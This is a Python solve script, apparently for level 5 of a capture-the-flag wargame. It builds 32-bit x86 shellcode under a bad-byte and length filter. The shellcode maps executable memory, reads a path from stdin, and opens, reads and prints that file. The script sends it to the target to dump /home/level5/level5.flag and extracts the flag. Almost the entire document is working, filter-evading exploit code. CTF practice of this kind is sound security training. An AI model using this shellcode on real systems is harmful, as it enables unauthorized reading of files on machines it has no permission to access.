#!/usr/bin/env python3
import re

import solve_level5 as base

FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def build_payload() -> bytes:
    sc = base.asm(
        """
        /* mmap2(NULL, 0x1000, PROT_READ|WRITE|EXEC, MAP_PRIVATE|ANON, 0, 0) */
        xor eax, eax
        mov al, 0xc0
        xor ebx, ebx
        xor ecx, ecx
        mov ch, 0x10
        xor edx, edx
        mov dl, 7
        mov esi, edx
        add esi, 0x1b
        mov edi, ebx
        mov ebp, ebx
        int 0x80
        mov edi, eax

        /* read(0, map, 32) */
        xor eax, eax
        mov al, 3
        xor ebx, ebx
        mov ecx, edi
        mov dl, 32
        int 0x80

        /* open(map, O_RDONLY) */
        xor eax, eax
        mov al, 4
        add al, 1
        mov ebx, edi
        xor ecx, ecx
        int 0x80

        /* read(fd, map, 255) */
        mov ebx, eax
        xor eax, eax
        mov al, 3
        mov ecx, edi
        xor edx, edx
        mov dl, 0xfe
        add dl, 1
        int 0x80

        /* write(1, map, bytes_read) */
        mov edx, eax
        xor eax, eax
        mov al, 4
        xor ebx, ebx
        add bl, 1
        mov ecx, edi
        int 0x80

        /* exit(0) */
        xor eax, eax
        add al, 1
        xor ebx, ebx
        int 0x80
        """
    )
    hits = sorted(set(sc) & base.BAD)
    print(f"len={len(sc)} bad_hits={[hex(x) for x in hits]} hex={sc.hex()}")
    if hits or len(sc) > 100:
        raise RuntimeError("payload violates filter")
    return sc


def main():
    sc = build_payload()
    out = base.run_shellcode(sc, post_send=b"/home/level5/level5.flag\x00\n")
    text = out.decode("latin-1", errors="replace")
    print(text)
    m = FLAG_RE.search(out)
    if not m:
        raise RuntimeError("no flag")
    print(f"LEVEL5_FLAG={m.group(0).decode()}")


if __name__ == "__main__":
    main()
